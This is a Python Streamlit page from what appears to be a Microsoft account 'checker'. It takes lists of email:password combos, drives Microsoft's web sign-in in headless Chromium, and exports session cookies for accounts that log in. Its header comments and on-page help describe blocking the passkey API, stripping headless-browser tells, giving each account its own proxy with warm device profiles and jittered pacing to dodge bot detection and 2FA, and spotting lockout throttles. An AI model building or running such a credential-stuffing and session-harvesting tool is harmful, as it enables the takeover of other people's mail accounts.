# @@FILE pages/12_MS_Web.py blocks=20 version=v13.86
# @@BLOCK 000 FILE_HEADER deps=-
"""
pages/12_MS_Web.py - Microsoft account check by real web sign-in, with a live
trace, a scored proxy gate and the session it leaves behind.
=================================================================
WHY A WEB PAGE AND NOT IMAP
---------------------------
Basic auth for personal Microsoft mail is dead, so an IMAP attempt answers
"Basic authentication is disabled" for an account without an app password.
ms_oauth.py covers XOAUTH2. This page drives the real login page instead and
reads the verdict off the page, then exports the cookies that route produces.

THE PASSKEY, AND WHY THE FIRST BUILD FAILED
-------------------------------------------
The login page offers a passkey first and paints "Signing in with your
passkey... / Verifying ...". Behind that text it awaits
navigator.credentials.get(), and headless Chromium has no platform
authenticator to answer it, so the promise never settles and the password input
is never inserted. The block is at the API level, in an init script that runs
before any page script. The link click and "Sign in another way" are layers.

A PASSKEY FAILURE IS NOT A WRONG PASSWORD
-----------------------------------------
"We couldn't sign you in" with a **Try again** button, and "Face, fingerprint,
PIN or security key", both appear AFTER a correct password and both carry
"try again" or "passkey". The rejection table used to hold "try again", so a
passkey account was read as a bad password. Own signal now, and the flow
recovers by taking the escape and re-entering the password.

A THROTTLE IS NOT A WRONG PASSWORD EITHER
-----------------------------------------
"We can't sign you in - You've used an incorrect account or password too many
times" is a RATE LIMIT and carries the bare word "incorrect". Own status, never
retried, never proved on a mailbox it cannot open.

LOOKING LIKE A DEVICE
---------------------
One node per account (a proxy that rotates mid-flow is the strongest bot
signal), the account's own warm device profile reloaded first, a stealth script
that strips every documented headless tell, and jittered pacing. All four on.

PROOF, NOT OPTIMISM
-------------------
A submit is not a verdict. Every outcome except a rejection opens the mailbox,
and only a mailbox that shows a signed-in marker and HOLDS it returns valid.

OWA CAN ALSO BOUNCE TO A MARKETING PAGE
---------------------------------------
When its silent auth answers interaction_required the mail URL lands on
www.microsoft.com and never grows a mailbox. Named, retried once, failed fast.

THE PROXY PANEL
---------------
Controls live in the slide-out. THE PROBE BUTTON AND ITS TABLES STAY IN THE BODY
- they were moved into the collapsed drawer by mistake and the result was
invisible. `st.empty()` holds ONE element, so the verdict, the full TCP table
and the sample table each get their OWN slot; writing them to one slot meant the
twelve-row sample overwrote the hundred-and-forty-row screen.

AN UNTAGGED POOL UNDER us_only GOES NOWHERE
-------------------------------------------
`us_only` keeps only lines tagged '|us'. A pool with no tags loses every line and
the run silently goes direct on 140 proxies. The filter now falls back to the
whole pool and says so.

STICKY IS PER ATTEMPT, NOT FOREVER
----------------------------------
With 50 accounts and 10 nodes the index wraps, so five accounts share a node in
one run. Each account keeps its node for its whole check, and a transport retry
steps to the NEXT node instead of retrying a dead one on itself. Above three
accounts per node the page warns.

THE LIVE TRACE, AND WHY IT USED TO STALL
----------------------------------------
The run's callbacks fire on worker threads, and a bare thread has no Streamlit
script context - every widget write from there was dropped. A single painter
thread owns every widget write.

EVERYTHING SURVIVES A RELOAD AND A PAGE CHANGE
----------------------------------------------
Streamlit GARBAGE-COLLECTS session_state for widgets not rendered in a run, so a
widget key is not a store - navigating away deleted every value. Every setting is
mirrored into a `_sv_` shadow that no widget owns, and to a file under this
passkey's prefix. Clearing is per group, behind a confirm toggle by default.

WHAT IS WRITTEN, AND WHERE
--------------------------
Nothing for a failed account. A valid one writes four session files under this
passkey's own prefix in <hash>_ms_cookies/. The trace goes to
<hash>_ms_web_trace.log. Inspector bundles go under <hash>_ms_cookies/debug/.
Two people on one deployment share neither.
"""

import importlib
import json
import os
import queue
import sys
import threading
import time
from datetime import datetime

import streamlit as st
# @@END 000 FILE_HEADER

# @@BLOCK 001 PAGE_CONFIG deps=000
st.set_page_config(page_title="MS Web Checker - Mail Checker",
                   page_icon="\U0001f511", layout="wide",
                   initial_sidebar_state="collapsed")
# @@END 001 PAGE_CONFIG

# @@BLOCK 002 SYSPATH deps=000
THIS_DIR = os.path.dirname(os.path.abspath(__file__))
APP_DIR = os.path.dirname(THIS_DIR)
if APP_DIR not in sys.path:
    sys.path.insert(0, APP_DIR)
# @@END 002 SYSPATH

# @@BLOCK 003 THEME deps=002
_TH_DEFAULTS = {
    "bg": "#0b1020", "panel": "#141b30", "text": "#e6ebff",
    "accent": "#8b5cf6", "accent2": "#22d3ee", "g1": "#667eea", "g2": "#764ba2",
}


def _theme():
    base = dict(_TH_DEFAULTS)
    try:
        import auth
        p = auth.user_file("theme.json")
        if os.path.exists(p):
            with open(p, encoding="utf-8") as fh:
                data = json.load(fh)
            if isinstance(data, dict):
                base.update({k: v for k, v in data.items()
                             if k in base and isinstance(v, str)})
    except Exception:
        pass
    return base


_TH = _theme()
# @@END 003 THEME

# @@BLOCK 004 CSS deps=003
_CSS_TMPL = """
<style>
    .mw-hero {
        background: linear-gradient(135deg, __G1__ 0%, __G2__ 100%);
        padding: 18px 24px; border-radius: 14px; margin-bottom: 14px;
        border: 1px solid rgba(255,255,255,.12);
    }
    .mw-hero h1 { color: #fff !important; margin: 0; font-size: 1.45rem; font-weight: 800; }
    .mw-hero p { color: rgba(255,255,255,.93) !important; margin: 6px 0 0 0; font-size: .84rem; }
    .block-container, [data-testid="stMainBlockContainer"] {
        padding-top: 1.2rem !important; padding-bottom: 2rem !important;
        max-width: 1150px !important;
    }
    @media (max-width: 820px) {
        .block-container, [data-testid="stMainBlockContainer"] {
            padding-top: .55rem !important; padding-left: .7rem !important;
            padding-right: .7rem !important;
        }
        .mw-hero h1 { font-size: 1.15rem !important; }
    }
</style>
"""


def _css():
    return _CSS_TMPL.replace("__G1__", _TH["g1"]).replace("__G2__", _TH["g2"])


st.markdown(_css(), unsafe_allow_html=True)
# @@END 004 CSS

# @@BLOCK 005 HERO_GATE deps=004
st.markdown(
    '<div class="mw-hero"><h1>\U0001f511 Microsoft Web Checker</h1>'
    '<p>Signs in the way you do, with the passkey blocked at the API so the '
    'password form is the first thing painted. Every step is on the live trace.</p>'
    '</div>', unsafe_allow_html=True)

import auth

if not hasattr(auth, "fit_panel"):
    auth = importlib.reload(auth)

import audit_log as _audit

if not (hasattr(_audit, "page") and hasattr(_audit, "install")):
    try:
        _audit = importlib.reload(_audit)
    except Exception:
        pass
audit_log = _audit

if hasattr(audit_log, "page"):
    audit_log.page("pages/12_MS_Web.py")

if hasattr(audit_log, "install"):
    audit_log.install(st, "pages/12_MS_Web.py")

auth.require(st, "Unlock MS Web Checker")

auth.page_gate(st, os.path.basename(__file__), "MS Web Checker")

auth.fit(st)                        # CSS only, before the first widget

auth.fit_panel(st)                  # the controls; collapsed until tapped

auth.admin_panel(st)                # the keyring, after the gate

_TH = _theme()
st.markdown(_css(), unsafe_allow_html=True)
# @@END 005 HERO_GATE

# @@BLOCK 006 MODULE_STATE deps=005
import ms_web

if not (hasattr(ms_web, "run_batch") and hasattr(ms_web, "BLOCK_PASSKEY_JS")
        and hasattr(ms_web, "probe_proxies") and hasattr(ms_web, "pool_health")
        and hasattr(ms_web, "gate_pool") and hasattr(ms_web, "webshare_pull")
        and hasattr(ms_web, "probe_connect") and hasattr(ms_web, "inspect_one")
        and hasattr(ms_web, "zip_bundle") and hasattr(ms_web, "list_bundles")
        and hasattr(ms_web, "DEFAULT_CAPTURES") and hasattr(ms_web, "_THROTTLE")
        and hasattr(ms_web, "filter_pool") and hasattr(ms_web, "order_pool")
        and hasattr(ms_web, "score_rows") and hasattr(ms_web, "STEALTH_JS")
        and hasattr(ms_web, "accounts_per_proxy") and hasattr(ms_web, "_SECURE")
        and hasattr(ms_web, "geo_resolve") and hasattr(ms_web, "apply_geo")
        and hasattr(ms_web, "load_geo") and hasattr(ms_web, "save_geo")
        and hasattr(ms_web, "health_rows") and hasattr(ms_web, "pool_summary")
        and hasattr(ms_web, "dead_endpoints") and hasattr(ms_web, "country_census")
        and hasattr(ms_web, "_tagged_country") and hasattr(ms_web, "_strip_tag")
        and hasattr(ms_web, "_await_email") and hasattr(ms_web, "_page_blank")
        and hasattr(ms_web, "_press_secure") and hasattr(ms_web, "_settle_secure")
        and hasattr(ms_web, "_nudge_forward") and hasattr(ms_web, "AR_SHELLS")
        and hasattr(ms_web, "_push_through")):
    ms_web = importlib.reload(ms_web)

_OWNER_KEY = "_mw_owner"
_RESULTS_KEY = "_mw_results"
_STOP_KEY = "_mw_stop"
_TRACE_KEY = "_mw_trace"
_TRACE_LOCK = "_mw_trace_lock"
_PROBE_KEY = "_mw_probe"
_HEALTH_KEY = "_mw_health"
_INSPECT_KEY = "_mw_inspect"
_PENDING_KEY = "_mw_clear_pending"
_GEO_LOADED_KEY = "_mw_geo_loaded"
_LIVE_KEY = "_mw_live"
_TRACE_MAX = 3000

# ---- durable store ------------------------------------------------------
# A widget key is NOT a store: Streamlit garbage-collects session_state for
# widgets that are not rendered in a run, so navigating to another page deleted
# every value. Each setting is mirrored into a `_sv_` shadow that no widget owns.
_STATE_NAME = "ms_web_state.json"
_RUN_NAME = "ms_web_run.json"
_PARTIAL_NAME = "ms_web_partial.jsonl"
_RUN_LOCK = threading.Lock()
# RESOLVED ON THE MAIN THREAD, ONCE. THIS IS THE STOP FIX.
#
# auth.user_file() asks st.session_state for the passkey hash. A worker thread
# has no script-run context, so that read raises, _anon_id() catches it and falls
# back to "anonlocal". Every _partial_append and _run_save fired from on_result
# therefore wrote anonlocal_ms_web_partial.jsonl and anonlocal_ms_web_run.json,
# while the page read <hash>_ms_web_partial.jsonl. Two different files, both
# wrapped in try/except, so nothing complained: the results were written and the
# page never saw them, the record's `done` was empty so the banner said 26 of 26,
# and the record itself (written at run start on the main thread) kept the Resume
# offer up. A path is bound here now and no thread resolves one again.
_PATHS = {}
_SV = (
    "paste", "src", "proxies", "geo", "sticky", "pool_set", "country",
    "min_score", "own_conn", "gate", "min_alive", "min_frac", "force", "workers",
    "mode", "human", "warm", "show_trace", "levels", "follow", "ws", "ws_notes",
    "debug", "dbg_capture", "dbg_shots", "dbg_shots_max", "dbg_only",
    "dbg_combo", "dbg_click", "confirm_clear",
)


def _owner():
    try:
        return os.path.basename(auth.user_file("")) or ""
    except Exception:
        return ""


def _state_path():
    p = _PATHS.get("state")
    if p:
        return p
    try:
        return auth.user_file(_STATE_NAME)
    except Exception:
        return ""


def _geo_path():
    try:
        return auth.user_file("proxy_geo.json")
    except Exception:
        return "proxy_geo.json"


def _run_path():
    p = _PATHS.get("run")
    if p:
        return p
    try:
        return auth.user_file(_RUN_NAME)
    except Exception:
        return _RUN_NAME


def _partial_path():
    p = _PATHS.get("partial")
    if p:
        return p
    try:
        return auth.user_file(_PARTIAL_NAME)
    except Exception:
        return _PARTIAL_NAME


def _bind_paths():
    """Freeze this passkey's three store paths, from a thread that can see them."""
    try:
        _PATHS["state"] = _state_path()
        _PATHS["run"] = _run_path()
        _PATHS["partial"] = _partial_path()
    except Exception:
        pass


def _run_load():
    """The unfinished-run record, or {}."""
    path = _run_path()
    if not path or not os.path.exists(path):
        return {}
    try:
        with open(path, encoding="utf-8") as fh:
            data = json.load(fh)
    except Exception:
        return {}
    if not isinstance(data, dict) or not isinstance(data.get("combos"), list):
        return {}
    return data


def _run_save(record):
    path = _run_path()
    if not path or not isinstance(record, dict):
        return
    try:
        folder = os.path.dirname(path)
        if folder:
            os.makedirs(folder, exist_ok=True)
        with _RUN_LOCK:
            tmp = path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump(record, fh)
            os.replace(tmp, path)
    except Exception:
        pass


def _run_clear():
    try:
        os.remove(_run_path())
    except Exception:
        pass


def _partial_append(row):
    """One JSON line per finished account, written from the worker thread.

    The record is rewritten whole, so it is only ever as fresh as its last
    successful write - and that write used to resolve its path through
    session_state, which a bare worker thread does not own. The path is bound
    now, and this is append-only and needs no Streamlit at all: even if a record
    write is lost, the accounts that finished are still on disk and can be
    painted again.
    """
    path = _partial_path()
    if not path:
        return
    try:
        folder = os.path.dirname(path)
        if folder:
            os.makedirs(folder, exist_ok=True)
        with _RUN_LOCK:
            with open(path, "a", encoding="utf-8") as fh:
                fh.write(json.dumps({"email": row.get("email"),
                                     "status": row.get("status"),
                                     "detail": row.get("detail"),
                                     "node": row.get("node") or ""}) + "\n")
    except Exception:
        pass


def _partial_read():
    """{email: entry} from the append-only file. Later lines win."""
    path = _partial_path()
    out = {}
    if not path or not os.path.exists(path):
        return out
    try:
        with open(path, encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                try:
                    item = json.loads(line)
                except Exception:
                    continue
                if isinstance(item, dict) and item.get("email"):
                    out[item["email"]] = item
    except Exception:
        return out
    return out


def _partial_clear():
    try:
        os.remove(_partial_path())
    except Exception:
        pass


def _seed_results_from_record():
    """Rebuild the results table from what finished, before the next paint.

    The record and the partial file are the only things that outlive a script
    run, and a worker thread cannot reach session_state at all - so on a stop
    they are the ONLY record of what happened. Every account they name is put
    back on the page, marked `partial`, with the remainder still resumable.

    Rows already on screen win on cookies: a reload after a finished run must not
    throw away a jar it already holds.
    """
    rec = _run_load()
    done = dict(rec.get("done") or {})
    for email, hit in _partial_read().items():
        done.setdefault(email, hit)
    if not done:
        return
    prev = {}
    for r in (st.session_state.get(_RESULTS_KEY) or []):
        if isinstance(r, dict) and r.get("email"):
            prev[r["email"]] = r
    seed = []
    for combo in rec.get("combos") or []:
        if not isinstance(combo, list) or len(combo) != 2 or not combo[0]:
            continue
        hit = done.get(combo[0])
        if not hit:
            continue
        row = dict(prev.get(combo[0]) or {})
        row.update({"email": combo[0], "password": combo[1],
                    "status": hit.get("status"), "detail": hit.get("detail"),
                    "node": hit.get("node") or ""})
        row.setdefault("cookies", [])
        row.setdefault("storage_state", None)
        row.setdefault("files", {})
        row["partial"] = True
        seed.append(row)
    if seed:
        st.session_state[_RESULTS_KEY] = seed


def _sv(key, default=None):
    v = st.session_state.get("_sv_" + key)
    return default if v is None else v


def _sv_set(key, value):
    st.session_state["_sv_" + key] = value


def _save_state():
    path = _state_path()
    if not path:
        return
    try:
        blob = {k: st.session_state.get("_sv_" + k) for k in _SV
                if ("_sv_" + k) in st.session_state}
    except Exception:
        # A bare worker thread has no session to read. Return instead of writing
        # an empty blob over a good file.
        return
    res = st.session_state.get(_RESULTS_KEY)
    if isinstance(res, list):
        blob["_results"] = [{k: v for k, v in r.items() if k != "storage_state"}
                            for r in res]
    tr = st.session_state.get(_TRACE_KEY)
    if isinstance(tr, list):
        blob["_trace"] = tr[-800:]
    hl = st.session_state.get(_HEALTH_KEY)
    if isinstance(hl, dict) and hl:
        blob["_health"] = hl
    try:
        folder = os.path.dirname(path)
        if folder:
            os.makedirs(folder, exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(blob, fh)
    except Exception:
        pass


def _load_state():
    path = _state_path()
    if not path or not os.path.exists(path):
        return
    try:
        with open(path, encoding="utf-8") as fh:
            blob = json.load(fh)
    except Exception:
        return
    if not isinstance(blob, dict):
        return
    for k in _SV:
        if k in blob and ("_sv_" + k) not in st.session_state:
            st.session_state["_sv_" + k] = blob[k]
    if "_results" in blob and _RESULTS_KEY not in st.session_state:
        st.session_state[_RESULTS_KEY] = blob["_results"]
    if "_trace" in blob and _TRACE_KEY not in st.session_state:
        st.session_state[_TRACE_KEY] = blob["_trace"]
    if isinstance(blob.get("_health"), dict) and _HEALTH_KEY not in st.session_state:
        st.session_state[_HEALTH_KEY] = blob["_health"]


_SV_CLEAR = {
    "combos": ("paste",),
    "proxies": ("proxies", "geo", "ws", "ws_notes", "src", "pool_set", "country",
                "min_score", "own_conn", "sticky"),
    "settings": ("gate", "min_alive", "min_frac", "force", "workers", "mode",
                 "human", "warm", "show_trace", "levels", "follow"),
    "inspector": ("debug", "dbg_capture", "dbg_shots", "dbg_shots_max",
                  "dbg_only", "dbg_combo", "dbg_click"),
}


def _clear(which):
    """Clear one saved group, or everything."""
    if which == "all":
        for k in _SV:
            st.session_state.pop("_sv_" + k, None)
        st.session_state.pop(_RESULTS_KEY, None)
        st.session_state.pop(_TRACE_KEY, None)
        st.session_state.pop(_HEALTH_KEY, None)
        st.session_state.pop(_INSPECT_KEY, None)
    else:
        for k in _SV_CLEAR.get(which, ()):
            st.session_state.pop("_sv_" + k, None)
        if which == "proxies":
            st.session_state.pop(_HEALTH_KEY, None)
        if which == "results":
            st.session_state.pop(_RESULTS_KEY, None)
        if which == "trace":
            st.session_state.pop(_TRACE_KEY, None)
        if which == "inspector":
            st.session_state.pop(_INSPECT_KEY, None)
    if which in ("all", "proxies"):
        # The detected country cache goes with the pool it describes.
        st.session_state[_GEO_LOADED_KEY] = False
        ms_web.save_geo(_geo_path(), {})
    if which in ("all", "combos", "results"):
        _run_clear()
        _partial_clear()
    st.session_state.pop(_PENDING_KEY, None)
    _save_state()


_owner = _owner()
_bind_paths()
if st.session_state.get(_OWNER_KEY) != _owner:
    st.session_state[_OWNER_KEY] = _owner
    for _k in (_RESULTS_KEY, _STOP_KEY, _TRACE_KEY, _PROBE_KEY, _HEALTH_KEY,
               _INSPECT_KEY, _LIVE_KEY):
        st.session_state.pop(_k, None)
    st.session_state[_GEO_LOADED_KEY] = False
    _load_state()

# A stopped run, or a reload mid-run, must still show what finished.
_seed_results_from_record()

if not isinstance(st.session_state.get(_TRACE_KEY), list):
    st.session_state[_TRACE_KEY] = []
if not isinstance(st.session_state.get(_TRACE_LOCK), type(threading.Lock())):
    st.session_state[_TRACE_LOCK] = threading.Lock()


@st.cache_resource(show_spinner=False)
def _ensure_chromium():
    return ms_web.chromium_ready(install=True)


def _out_dir():
    try:
        return os.path.dirname(auth.user_file(os.path.join("ms_cookies", "x")))
    except Exception:
        return "ms_cookies"


def _debug_root():
    return os.path.join(_out_dir(), "debug")


def _trace_file():
    p = _PATHS.get("trace")
    if p:
        return p
    try:
        return auth.user_file("ms_web_trace.log")
    except Exception:
        return "ms_web_trace.log"


def _ledger(action, note, n=0):
    try:
        if hasattr(audit_log, "note"):
            audit_log.note(st, action, note, count=n)
        elif hasattr(audit_log, "flash"):
            audit_log.flash(st, "OK", "%s: %s" % (action, note))
    except Exception:
        pass
# @@END 006 MODULE_STATE

# @@BLOCK 007 DESCRIPTION deps=006
st.markdown("### 1. Read this once")
with st.expander("\U0001f4d6 What the passkey does, how it is blocked, and how "
                 "to look like a device", expanded=False):
    st.markdown(
        "**Why not IMAP.** Microsoft switched off basic auth for personal mail. "
        "An IMAP attempt answers *Basic authentication is disabled* even on a "
        "correct password. This page drives `login.live.com` instead.\n\n"
        "**How the passkey is blocked.** Not by clicking. The login page awaits "
        "`navigator.credentials.get()`, which never settles in a headless browser "
        "with no platform authenticator, so the password field is never inserted. "
        "An init script runs before any page script and rejects it at once.\n\n"
        "**If the passkey still fails.** *We couldn't sign you in* with **Try "
        "again**, or *Face, fingerprint, PIN or security key*, is the passkey "
        "being refused, not the password. The flow takes the escape and re-enters "
        "the password itself, up to twice.\n\n"
        "**If the account is throttled.** *You've used an incorrect account or "
        "password too many times* is a rate limit, not a rejection. Own verdict, "
        "never retried, never proved on a mailbox it cannot open.\n\n"
        "**Fewer 2FA, in the order that matters.** One node per account. The "
        "account's own warm device profile reloaded first. The stealth script. "
        "Jittered pacing. A transport retry still moves to another node, so a "
        "dead one is never retried on itself.\n\n"
        "**The proof.** A submit is not a verdict. Every outcome except a "
        "rejection opens the mailbox, and only a mailbox that shows a signed-in "
        "marker and holds it returns **valid**.\n\n"
        "**The proxy panel** is in the slide-out; the probe button and its tables "
        "stay here in the body. TCP over the pool, then a real HTTPS request "
        "through a sample of the survivors, scored by latency.\n\n"
        "**Everything survives a reload and a page change.** Clear per group at "
        "the bottom, behind a confirm by default.\n\n"
        "**Limits.** Keep workers at 2-3. 2FA accounts correctly return **2FA**: "
        "the password is proven, the factor cannot be answered headlessly."
    )
# @@END 007 DESCRIPTION

# @@BLOCK 008 INPUT deps=007
st.markdown("### 2. Accounts")
st.caption("One `email:password` per line. Duplicates and blank lines are dropped.")

_paste = st.text_area("Combos", height=170, key="_mw_paste",
                      value=_sv("paste", ""),
                      placeholder="someone@outlook.com:Password1\nother@hotmail.com:Password2")
_sv_set("paste", _paste)


def _parse(raw):
    seen, out = set(), []
    for line in (raw or "").splitlines():
        line = line.strip()
        if not line or ":" not in line:
            continue
        email, password = line.split(":", 1)
        email = email.strip()
        if not email or not password:
            continue
        if email.lower() in seen:
            continue
        seen.add(email.lower())
        out.append((email, password))
    return out


_accounts = _parse(_paste)
st.caption("**%d** usable combo(s)." % len(_accounts))
# @@END 008 INPUT

# @@BLOCK 009 PROXY deps=008
# Controls only. The probe button and its tables are in the body, below.
with st.sidebar:
    st.markdown("#### Proxy panel")

    PROXY_FILE = "proxies.txt"
    SRC_SECRET_FILE = "proxies_secret.txt"
    SRC_CUSTOM_FILE = "proxies_custom.txt"
    ALL_FILE = "proxies_all.txt"

    _SOURCES = ("Direct (my IP)", "Merged pool (proxies.txt)",
                "Provider list (proxies_secret.txt)",
                "My pasted list (proxies_custom.txt)",
                "Raw fetched pool (proxies_all.txt)", "Paste below",
                "Deployment secrets")

    def _user_lines(name):
        for cand in (auth.user_file(name), name):
            try:
                if os.path.exists(cand):
                    with open(cand, encoding="utf-8", errors="ignore") as fh:
                        return [l.strip() for l in fh
                                if l.strip() and not l.strip().startswith("#")]
            except Exception:
                continue
        return []

    def _secret_value(name):
        try:
            val = st.secrets.get(name)
            if val:
                return val
        except Exception:
            pass
        try:
            return os.getenv(name)
        except Exception:
            return None

    def _as_lines(raw):
        if not raw:
            return []
        if isinstance(raw, str):
            return [x.strip() for x in raw.splitlines() if x.strip()]
        try:
            return [str(x).strip() for x in raw if str(x).strip()]
        except Exception:
            return []

    _oxy = _as_lines(_secret_value("OXYLABS_BASE")) or _as_lines(
        _secret_value("OXYLABS_PROXIES"))
    _ws_keys = _as_lines(_secret_value("WEBSHARE_KEYS"))

    _src_saved = _sv("src", _SOURCES[0])
    _src = st.radio("Proxy source", _SOURCES, key="_mw_src",
                    index=_SOURCES.index(_src_saved) if _src_saved in _SOURCES
                    else 0)
    _sv_set("src", _src)

    if _src == "Paste below":
        _prox_paste = st.text_area("Proxy lines", height=110, key="_mw_proxies",
                                   value=_sv("proxies", ""),
                                   placeholder="host:port\nuser:pass@host:port")
        _sv_set("proxies", _prox_paste)
    elif _src == "Deployment secrets":
        st.caption("Oxylabs lines: **%d**. Webshare keys: **%d**."
                   % (len(_oxy), len(_ws_keys)))
        if st.button("Pull Webshare lines", width="stretch",
                     disabled=not _ws_keys,
                     help="Calls the Webshare list API. Listing only."):
            with st.spinner("pulling %d key(s)" % len(_ws_keys)):
                _pulled, _notes = ms_web.webshare_pull(_ws_keys)
            _sv_set("ws", _pulled)
            _sv_set("ws_notes", _notes)
            st.success("%d line(s) pulled." % len(_pulled))
        _ws_notes = _sv("ws_notes", []) or []
        if _ws_notes:
            st.caption("  \u00b7  ".join(_ws_notes))
    elif _src in ("Merged pool (proxies.txt)", "Provider list (proxies_secret.txt)",
                  "My pasted list (proxies_custom.txt)",
                  "Raw fetched pool (proxies_all.txt)"):
        _name = {"Merged pool (proxies.txt)": PROXY_FILE,
                 "Provider list (proxies_secret.txt)": SRC_SECRET_FILE,
                 "My pasted list (proxies_custom.txt)": SRC_CUSTOM_FILE,
                 "Raw fetched pool (proxies_all.txt)": ALL_FILE}[_src]
        _n_have = len(_user_lines(_name))
        if _n_have:
            st.caption("Using **%d** line(s) from `%s`." % (_n_have, _name))
        else:
            st.warning("`%s` is empty for this passkey." % _name)

    if _src == "Merged pool (proxies.txt)":
        _pool_lines = _user_lines(PROXY_FILE)
    elif _src == "Provider list (proxies_secret.txt)":
        _pool_lines = _user_lines(SRC_SECRET_FILE)
    elif _src == "My pasted list (proxies_custom.txt)":
        _pool_lines = _user_lines(SRC_CUSTOM_FILE)
    elif _src == "Raw fetched pool (proxies_all.txt)":
        _pool_lines = _user_lines(ALL_FILE)
    elif _src == "Paste below":
        _pool_lines = [l.strip() for l in (_sv("proxies", "") or "").splitlines()
                       if l.strip()]
    elif _src == "Deployment secrets":
        _pool_lines = list(_oxy) + list(_sv("ws", []) or [])
    else:
        _pool_lines = []

    st.markdown("###### Country and region")
    if not st.session_state.get(_GEO_LOADED_KEY):
        st.session_state[_GEO_LOADED_KEY] = True
        if not _sv("geo"):
            _sv_set("geo", ms_web.load_geo(_geo_path()))
    _geo_map = _sv("geo") or {}
    # Tag first, then count, so the caption cannot say "0 already tagged" while
    # the table below shows '|us'.
    _pool_lines = ms_web.apply_geo(_pool_lines, _geo_map)
    _tagged_now = len([l for l in _pool_lines if ms_web._tagged_country(l)])
    _known_now = len([l for l in _pool_lines if not ms_web._tagged_country(l)
                      and (_geo_map.get(ms_web._strip_tag(l)) or {})])
    st.caption("**%d** of **%d** line(s) have a country and region (%d already "
               "tagged). Probing resolves the rest." %
               (_tagged_now + _known_now, len(_pool_lines), _tagged_now))

    _gb1, _gb2 = st.columns(2)
    with _gb1:
        _geo_go = st.button("Detect countries", width="stretch",
                            disabled=not _pool_lines,
                            help="Looks each node's exit IP up on ip-api and "
                                 "keeps its country and region. Cached, so it "
                                 "is a one-off per pool.")
    with _gb2:
        _geo_forget = st.button("Forget countries", width="stretch",
                                disabled=not _geo_map and not _tagged_now)

    if _geo_go:
        with st.spinner("looking up %d line(s)" % len(_pool_lines)):
            _geo_found, _geo_notes, _geo_pending = ms_web.geo_resolve(
                _pool_lines, _geo_map)
        if _geo_found:
            _geo_map = dict(_geo_map)
            _geo_map.update(_geo_found)
            _sv_set("geo", _geo_map)
            ms_web.save_geo(_geo_path(), _geo_map)
            _ledger("ms-web geo", "%d line(s) resolved" % len(_geo_found),
                    n=len(_geo_found))
            _pool_lines = ms_web.apply_geo(_pool_lines, _geo_map)
            st.success("%d line(s) resolved to a country and region."
                       % len(_geo_found))
        elif _geo_pending == 0:
            st.info("Every line already has a country and region. Nothing left "
                    "to look up.")
        else:
            st.warning("No country came back for %d line(s). The pool stays "
                       "untagged, so a country filter will fall back to all of "
                       "it." % _geo_pending)
        for _geo_note in _geo_notes[:4]:
            st.caption(_geo_note)

    if _geo_forget:
        _sv_set("geo", {})
        ms_web.save_geo(_geo_path(), {})
        st.rerun()

    st.markdown("###### Routing")
    _POOL_SETS = ("all", "mix", "us_only", "country")
    _ps_saved = _sv("pool_set", "all")
    _pool_set = st.selectbox("Pool set", _POOL_SETS, key="_mw_pool_set",
                             index=_POOL_SETS.index(_ps_saved)
                             if _ps_saved in _POOL_SETS else 0,
                             help="A line can be tagged '|us' or '|ng'. Untagged "
                                  "lines only survive 'all' and 'mix' - a filter "
                                  "that empties the pool falls back to it.")
    _sv_set("pool_set", _pool_set)
    if _pool_set == "country":
        _country = st.text_input("Country tag", key="_mw_country",
                                 value=_sv("country", ""), max_chars=2,
                                 placeholder="us")
        _sv_set("country", _country)
    else:
        _country = ""

    _min_score = st.slider("Min proxy score", 0, 100, key="_mw_min_score",
                           step=5, value=int(_sv("min_score", 0)),
                           help="100 at 20 ms, 0 at 2000 ms, dead is 0.")
    _sv_set("min_score", _min_score)

    _own_conn = st.toggle("My own connection (direct fallback)",
                          key="_mw_own_conn", value=bool(_sv("own_conn", False)),
                          help="Append your own IP as a marked last resort.")
    _sv_set("own_conn", _own_conn)

    _sticky = st.toggle("One proxy per account", key="_mw_sticky",
                        value=bool(_sv("sticky", True)),
                        help="Strongly recommended. A proxy that rotates "
                             "mid-flow is the strongest bot signal.")
    _sv_set("sticky", _sticky)

    st.markdown("###### Gate")
    _gate_on = st.toggle("Gate the run", key="_mw_gate",
                         value=bool(_sv("gate", True)),
                         help="Screen the pool before anything launches and "
                              "block a bad one.")
    _sv_set("gate", _gate_on)
    _min_alive = st.number_input("Minimum alive", 1, 200, key="_mw_min_alive",
                                 value=int(_sv("min_alive", 1)),
                                 help="A hard count floor. 1 means at least one "
                                      "node must answer or the run is blocked.")
    _sv_set("min_alive", _min_alive)
    _min_frac = st.slider("Minimum alive share (%)", 0, 100, key="_mw_min_frac",
                          step=5, value=int(_sv("min_frac", 15)),
                          help="A proportion floor, so 5 survivors out of 140 "
                               "(3.6%) blocks instead of scraping through.")
    _sv_set("min_frac", _min_frac)
    _force = st.toggle("Start anyway when blocked", key="_mw_force",
                       value=bool(_sv("force", False)),
                       help="The gate still runs and reports, but a block no "
                            "longer stops the run.")
    _sv_set("force", _force)
# @@END 009 PROXY

# @@BLOCK 010 POOL_GATE deps=009
st.markdown("### 3. Proxy management & health")
st.caption("Screened before the run: TCP over the whole pool, then a real HTTPS "
           "request through a sample of the survivors, scored by latency and "
           "resolved to a country and region. A dead pool, a thin pool, a sample "
           "that cannot proxy, or a best score under your floor blocks the run. "
           "Direct is never blocked.")

_good_pool, _bad_pool = ms_web.clean_proxies(_pool_lines)
if _own_conn:
    _good_pool = list(_good_pool) + [ms_web.DIRECT_PREFIX + "own"]
if _bad_pool:
    st.caption("\u26a0 %d line(s) do not parse: %s"
               % (len(_bad_pool), ", ".join(_bad_pool[:3])))

_tagged_pool = len([l for l in _good_pool if ms_web._tagged_country(l)])
_us_pool = len([l for l in _good_pool if ms_web._tagged_country(l) == "us"])
if _tagged_pool:
    st.caption("%d of %d line(s) carry a country tag (%d US)."
               % (_tagged_pool, len(_good_pool), _us_pool))
elif _pool_set in ("us_only", "country"):
    st.warning("No line carries a country tag, so the `%s` filter would drop the "
               "whole pool and fall back to all of it. Press **Probe the pool "
               "now** - it resolves country and region as it screens."
               % _pool_set)

_hb1, _hb2 = st.columns([0.42, 0.58])
with _hb1:
    _probe_now = st.button("Probe the pool now", width="stretch",
                           disabled=not _good_pool,
                           help="Screens every line, resolves country and "
                                "region, and scores it.")
with _hb2:
    _per = ms_web.accounts_per_proxy(len(_accounts), _good_pool)
    st.caption("**%d** usable line(s), set `%s`, floor %d, %.1f account(s) per "
               "node." % (len(_good_pool), _pool_set, _min_score, _per))

